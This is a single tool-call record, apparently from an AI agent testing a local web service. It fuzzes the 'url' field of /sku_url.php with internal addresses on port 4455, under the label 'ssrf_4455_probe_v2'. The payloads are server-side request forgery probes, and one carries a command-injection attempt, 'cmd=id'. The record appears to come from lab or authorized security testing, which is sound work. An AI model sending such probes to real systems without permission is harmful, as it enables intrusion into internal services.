# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-requests":5,"packet":"POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nurl={{params(u)}}","variables":{"u":["http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3F","http%3A%2F%2F127.0.0.1%3A4455%2Fprocess","http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3Fdebug%3D1","http%3A%2F%2F127.0.0.1%3A4455%2F%3Fcmd%3Did","http%3A%2F%2F127.0.0.1%3A4455%2Fstatus"]}},"identifier":"ssrf_4455_probe_v2"}
```

